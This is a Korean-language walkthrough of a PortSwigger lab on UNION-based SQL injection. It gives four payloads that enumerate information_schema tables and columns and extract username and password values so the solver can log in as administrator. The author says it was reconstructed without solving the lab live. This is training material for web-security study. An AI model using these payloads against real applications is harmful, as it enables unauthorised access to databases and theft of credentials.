# UNION 공격으로 DB 내용 나열 (Oracle 외)

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

사용자 테이블을 찾아 administrator의 비밀번호를 얻고 로그인한다.

## 풀이

1. 컬럼 수(2개)와 텍스트 컬럼 확인.

   ```
   ' UNION SELECT NULL,NULL--
   ```

2. 테이블 목록에서 users 성격의 테이블 찾기. 이름이 랜덤이다.

   ```
   ' UNION SELECT table_name, NULL FROM information_schema.tables--
   ```

3. 그 테이블의 컬럼 이름 조회.

   ```
   ' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_abcde'--
   ```

4. username/password 컬럼에서 값 추출.

   ```
   ' UNION SELECT username_abc, password_xyz FROM users_abcde--
   ```

5. administrator 비밀번호로 로그인.

## 포인트

- 테이블·컬럼명이 요청마다 랜덤 생성되므로, 2~4단계에서 찾은 **실제 이름**을 그대로 써야 한다.
